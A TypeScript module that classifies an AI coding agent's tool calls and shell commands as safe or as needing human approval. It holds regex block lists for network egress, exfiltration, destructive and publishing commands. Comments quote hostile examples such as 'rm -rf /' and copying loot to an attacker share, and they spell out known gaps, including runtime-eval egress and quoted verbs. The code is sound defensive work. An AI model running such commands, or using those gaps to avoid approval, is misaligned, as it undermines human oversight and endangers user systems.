import { classifyOpsTool } from "@/lib/ops/registry"

export type RiskTier = "safe" | "guarded"

// Fail-closed: anything not explicitly allowlisted is guarded.
const SAFE_TOOLS = new Set([
  "read_system_data",
  "run_audit",
  "create_ticket",
  "create_branch_artifact",
  "generate_report",
])

export function classifyTool(tool: string): RiskTier {
  return SAFE_TOOLS.has(tool) ? "safe" : "guarded"
}

// Agent tools that are confined to the run's worktree (or read-only) and may
// execute without approval. Bash is deliberately NOT here — it is inspected
// per-command below.
const SAFE_AGENT_TOOLS = new Set([
  "Read",
  "Glob",
  "Grep",
  "WebSearch",
  "WebFetch",
  "Write",
  "Edit",
  "NotebookEdit",
])

// A command is safe only if it is a single command (no chaining/pipes/subshells
// that could smuggle a destructive step) AND its head is on the safe list AND
// it contains no destructive flag pattern. Anything else fails closed.
const SHELL_COMPOSITION = /[;&|`$()><]|\n/
// Destructive/outward content anywhere in the command forces `guarded`,
// regardless of the head — this closes smuggle vectors like `find . -delete`,
// `npm exec -- rm -rf /`, `bash -c "..."`, and inline-eval `-c`/`-e` flags.
const DESTRUCTIVE_PATTERN =
  /(^|\s)(rm|rmdir|rd|del)(\s|$)|--?delete\b|(^|\s)-exec\b|reset\s+--hard\b|clean\s+-\S*f|\bpush\b|\bmerge\b|\brebase\b|\bpublish\b|\bdeploy\b|\b(bash|sh|zsh|dash|eval)\b|(^|\s)-(c|e|p|pe|ep|print|eval)(\s|$)|(^|\s)--(print|eval)(\s|$)|\.\.[\\/]|(^|\s)(curl|wget)(\s|$)/i

// Head commands that are safe on their own. `git` is special-cased so only
// branch-local subcommands pass.
const SAFE_HEADS = new Set([
  "ls", "cat", "pwd", "echo", "head", "tail", "grep", "rg", "find", "wc",
  "node", "npm", "npx", "pnpm", "yarn", "python", "python3", "pytest",
  "tsc", "eslint", "prettier", "vitest", "jest",
])
const SAFE_GIT_SUBCOMMANDS = new Set([
  "status", "diff", "log", "show", "add", "commit", "checkout", "branch",
  "switch", "restore", "stash", "fetch", "rev-parse", "worktree",
])

// ─── Agent mode (default-allow) junction list ─────────────────────────────
// In an agent code/pipeline session, bash runs FREE unless it touches an
// outward or irreversible junction. This is the whole security model for
// agent bash — everything here pauses for one-click human approval.
//
// NOTE on scope: this is a best-effort junction *guard*, not a sandbox. It
// cannot catch network egress performed inside a language runtime (e.g.
// `node -e "fetch(...)"`, `python -c "requests.get(...)"`, or a bare
// `powershell -Command "..."` invocation) — that is arbitrary local code
// execution, which the threat model already accepts as un-pre-approvable
// (see DESTRUCTIVE_PATTERN's inline-eval handling in strict mode for the
// analogous call). OAuth-token confinement does not depend on this list
// catching every egress path; it relies on token scoping elsewhere.
// Separately: bash-mediated filesystem writes (redirection, cp/mv/tee/etc.)
// are guarded by the junction list below (MUTATING_HEAD / REDIRECT_OUT), NOT
// by worktree confinement — the worktree boundary only constrains the
// Write/Edit *tools*, which bash entirely bypasses.
//
// Several patterns below are deliberately loose (`[\s\S]*` gaps, bare `\b`
// binary names) so that inserting options, `&&`-chaining, or shell
// metacharacters next to a junction verb cannot smuggle it past the guard.
// Over-guarding (e.g. a chain that merely contains the substring "push") is
// acceptable here — the fallback is a one-click human approval, not a block.
const JUNCTION_PATTERNS: RegExp[] = [
  /\bgit(\.exe)?\b[\s\S]*\bpush\b/i,                             // any `git ... push`, incl. -C/-c/--git-dir options and git.exe
  /\bgit(\.exe)?\b[\s\S]*\bworktree\s+remove\b/i,               // destroy a worktree
  /\bgit(\.exe)?\b[\s\S]*\b(reset\s+--hard|filter-branch)\b/i,  // history rewrite
  /\bgit(\.exe)?\b[\s\S]*\bclean\s+-\S*f/i,                     // force-clean
  /--force(-with-lease)?\b/i,                                   // any force flag
  /\b(npm|yarn|pnpm)(\.cmd)?\b[\s\S]*\bpublish\b/i,             // package publish, incl. --registry=... options
  /\bcargo\s+publish\b/i,
  /\bdocker\b[\s\S]*\bpush\b/i,                                 // docker ... push, incl. --config etc.
  /\bgh\s+release\b/i,
  /\btwine\b/i,
  // deploy/release as an actual INVOCATION — a run-script, a script/executable at
  // a command boundary, or a known deploy/IaC CLI subcommand. Deliberately NOT the
  // bare word "deploy": this repo has a `deploy/` directory and docs full of the
  // word, so `ls deploy`, `grep deploy`, `cat deploy/x`, and commit messages must
  // NOT trip it (the old `\b(deploy|release)\b` nagged on every one of those).
  /\b(?:npm|yarn|pnpm|bun|make|rake|just|task)\s+(?:run\s+)?[\w:.-]*\b(?:deploy|release)\b/i,        // npm run deploy, make release
  /(?:^|[\n;&|(`]|&&|\|\||\b(?:sh|bash|zsh|npx)\s+)\s*\.?\/?[\w./-]*\b(?:deploy|release)\b/i,        // ./deploy.sh, bash release.sh, bare deploy
  /\b(?:vercel|wrangler|netlify|flyctl|fly|serverless|sls|pulumi|kamal|cap|eb|fastlane)\s+[\w:.-]*\b(?:deploy|release|up)\b/i, // deploy CLIs
  /\b(?:kubectl\s+apply|helm\s+(?:install|upgrade)|terraform\s+apply|ansible-playbook)\b/i,         // IaC apply
  /\b(curl|wget|nc|ncat|ssh|scp|rsync)\b/i,                     // network egress, \b-anchored so it also catches $(curl ...), `curl ...`, ;curl, |curl
  /\b(Invoke-WebRequest|iwr)\b/i,
  /\b(Invoke-RestMethod|irm)\b/i,                                // PowerShell GET+POST egress, sibling of iwr above
  /\b(aws\s+s3|gsutil|az\s+storage\s+blob)\b/i,                 // cloud-storage upload CLIs — outbound exfil primitives
  /\bStart-BitsTransfer\b/i,                                     // Windows background transfer (upload/download)
  /\bpodman\s+push\b/i,
  /\bbun\s+publish\b/i,
]
// Destructive delete verbs, anchored on a word boundary so a subshell/command-
// substitution prefix ($(rm ...), `rm ...`, (rm ...)) can't evade the guard —
// same reasoning as the \b-anchored egress binaries above.
// In-workspace relative deletes (rm -rf build) run free.
const DESTRUCTIVE_HEAD = /\b(rm|rmdir|rd|del|Remove-Item)\b/i
// Mutating verbs that write/move/copy/link content elsewhere on disk. Bash
// mutates the filesystem through these just as surely as through rm — and
// worktree confinement (which only gates the Write/Edit *tools*) does not
// see or constrain any of them. Same word-boundary reasoning as above.
// In-workspace relative writes/moves/copies (cp a b, mv old new, tee out.txt)
// run free.
// `install` is excluded when it follows a package manager (npm/yarn/pnpm/
// pip/bun/cargo install ...) — that is common, in-workspace, and was
// wrongly pausing for approval; the bare coreutil `install` (which can write
// anywhere on disk, e.g. `install evil /usr/local/bin/x`) remains guarded.
const MUTATING_HEAD =
  /\b(mv|cp|tee|dd|ln|Move-Item|Copy-Item|Out-File|Set-Content|Add-Content)\b|(?<!\b(?:npm|yarn|pnpm|pip3?|bun|cargo)\s)\binstall\b/i
// Shared "this target is outside the workspace" sub-pattern: an absolute
// path (POSIX or Windows-drive), a bare/rooted `~`, a `..` traversal
// component, or a shell/PowerShell variable expansion ($HOME, $env:..,
// ${...}) — any of which can resolve outside the run's working directory.
// NOTE: the bare-root alternative is `\/(?:[^\s"']|$)`, not `\/[^\s"']` — a
// bare-root path ("rm -rf /") has nothing after the slash, and requiring a
// following character would let that exact case slip through as "safe".
// The ~(?=\W|$) lookahead accepts ~ followed by any non-word char (;|)&$, etc)
// or end-of-string, catching cases like $(rm -rf ~) where ~ is in a subshell.
// The `..` alternative mirrors that lookahead: `\.\.(?=[\\/\s"']|$)` accepts
// a bare `..` at a token boundary — end-of-string, whitespace, or a quote —
// not just `../`/`..\`. Without this, `rm -rf ..`/`cp secret ..` (with
// nothing after the `..`) slipped through as "safe", which from a worktree
// at <repo>/.worktrees/<runId> resolves to .worktrees/ — i.e. every sibling
// concurrent run. `a..b` (dots inside a filename) still does not match,
// since the lookahead requires a boundary char immediately after the dots.
// The trailing `\\\\[^\s"']` alternative catches UNC paths (`\\host\share`)
// for consistency with the PowerShell cmdlet guards elsewhere in this file
// (e.g. `Copy-Item loot \\attacker\share`). A bare `\`-rooted path (no
// leading drive letter, no UNC double-backslash) is NOT covered here — it's
// a residual gap; catching it cleanly without false-positiving an ordinary
// relative Windows path like `docs\y.md` was not worth the regex complexity.
const TARGET_PATH_SRC =
  String.raw`(\/(?:[^\s"']|$)|[A-Za-z]:[\\/]|~[\\/]|\.\.(?=[\\/\s"']|$)|~(?=\W|$)|\$\{?\w|\$env:|\\\\[^\s"'])`
const ABS_OR_TRAVERSAL = new RegExp(String.raw`(^|\s|=|["'])${TARGET_PATH_SRC}`)
// Redirection (`>`, `>>`) or a pipe into a PowerShell write cmdlet, aimed at
// an out-of-workspace target. This catches `echo x > /etc/hosts` and
// `Out-File`/`Set-Content`/`Add-Content` used via pipeline, which MUTATING_HEAD
// alone would miss because the head of the command (e.g. `echo`) is benign —
// the redirection target is what makes it outward.
const REDIRECT_OUT = new RegExp(
  String.raw`(>>?|\|\s*(Out-File|Set-Content|Add-Content))\s*["']?${TARGET_PATH_SRC}`,
  "i",
)
// Redirects to the null / std sinks (`> /dev/null`, `2>/dev/null`, `>NUL`,
// `2> /dev/stderr`) are NOT out-of-workspace writes — they are the shell's bit
// bucket / standard streams, which agents use constantly. `/dev/null` matches
// the absolute-path alternative in TARGET_PATH_SRC, so REDIRECT_OUT would
// otherwise flag it. Strip these sink redirects BEFORE the REDIRECT_OUT check
// so a genuine `> /etc/hosts` elsewhere in the same command is still caught.
// The `(?=$|\s|[;|&)])` boundary ensures `/dev/null/../../etc/passwd` (a real
// traversal that merely starts with the sink path) is NOT stripped.
const NULL_SINK_REDIRECT = /\d*>>?\s*["']?(\/dev\/(?:null|stdout|stderr)|NUL)(?=$|\s|["';|&)])/gi

// Quoted string literals ("...", '...') are command DATA — commit messages, echo
// text, `-m` arguments — not the command being invoked. Blank them before matching
// the junction VOCABULARY patterns, so `git commit -m "deploy the release"` or
// `echo "curl it"` no longer false-positive on deploy/release/push/curl. The path,
// redirect, and delete checks below deliberately run on the RAW command, so a
// quoted out-of-workspace target (`rm -rf "/etc"`, `echo x > "/etc/hosts"`) still
// guards. Accepted residual, consistent with the best-effort stance documented on
// JUNCTION_PATTERNS above: quoting a junction VERB itself (`git "push"`,
// `"curl" http://x`) evades the vocabulary match — but a determined/injected agent
// already has bash -c / runtime eval, so this grants no capability the threat model
// didn't already accept.
const QUOTED_LITERAL = /"(?:[^"\\]|\\.)*"|'[^']*'/g

function isAgentJunction(cmd: string, deployCommand?: string | null): boolean {
  const code = cmd.replace(QUOTED_LITERAL, " ")
  if (JUNCTION_PATTERNS.some((re) => re.test(code))) return true
  if (DESTRUCTIVE_HEAD.test(cmd) && ABS_OR_TRAVERSAL.test(cmd)) return true
  if (MUTATING_HEAD.test(cmd) && ABS_OR_TRAVERSAL.test(cmd)) return true
  if (REDIRECT_OUT.test(cmd.replace(NULL_SINK_REDIRECT, " "))) return true
  if (deployCommand && deployCommand.trim() && cmd.includes(deployCommand.trim())) return true
  return false
}

export function classifyBashCommand(
  cmd: string,
  opts: { mode?: "strict" | "agent"; deployCommand?: string | null } = {},
): RiskTier {
  const trimmed = cmd.trim()
  if (!trimmed) return "guarded" // malformed call — fail closed in both modes

  if (opts.mode === "agent") {
    return isAgentJunction(trimmed, opts.deployCommand) ? "guarded" : "safe"
  }

  // strict mode (unchanged): fail-closed allowlist
  if (SHELL_COMPOSITION.test(trimmed)) return "guarded"
  if (DESTRUCTIVE_PATTERN.test(trimmed)) return "guarded"
  const tokens = trimmed.split(/\s+/)
  const head = tokens[0]
  if (head === "git") {
    const sub = tokens[1] ?? ""
    return SAFE_GIT_SUBCOMMANDS.has(sub) ? "safe" : "guarded"
  }
  return SAFE_HEADS.has(head) ? "safe" : "guarded"
}

// A single `git push …` command with no chaining/redirection/subshells — the
// only thing the pipeline PUSH stage auto-runs. Rejecting any shell metacharacter
// keeps it from being a smuggle vector (`git push && rm -rf /`).
function isCleanGitPush(cmd: string): boolean {
  const t = cmd.trim()
  if (/[;&|`$()><]|\n/.test(t)) return false
  return /^git(?:\.exe)?\s+push\b/i.test(t)
}

export function classifyAgentTool(
  toolName: string,
  input: Record<string, unknown>,
  ctx: { deployStage?: boolean; deployCommand?: string | null; pushStage?: boolean } = {},
): RiskTier {
  // Pipeline verdict reporting has no side effects beyond persisting the verdict.
  if (toolName === "mcp__pipeline__submit_verdict") return "safe"
  if (toolName === "Bash") {
    // A deploy stage exists to run one admin-configured command with explicit
    // human sign-off — no bash auto-runs there, allowlisted or not.
    if (ctx.deployStage) return "guarded"
    // The pipeline PUSH stage's whole job is to push the already-reviewed commits.
    // Auto-run the push itself so the one-shot flow doesn't stop here (DEPLOY stays
    // the human checkpoint); any non-push command in that stage classifies normally.
    if (ctx.pushStage && isCleanGitPush(String(input.command ?? ""))) return "safe"
    return classifyBashCommand(String(input.command ?? ""), { mode: "agent", deployCommand: ctx.deployCommand })
  }
  const opsTier = classifyOpsTool(toolName)
  if (opsTier) return opsTier === "read" ? "safe" : "guarded"
  return SAFE_AGENT_TOOLS.has(toolName) ? "safe" : "guarded"
}
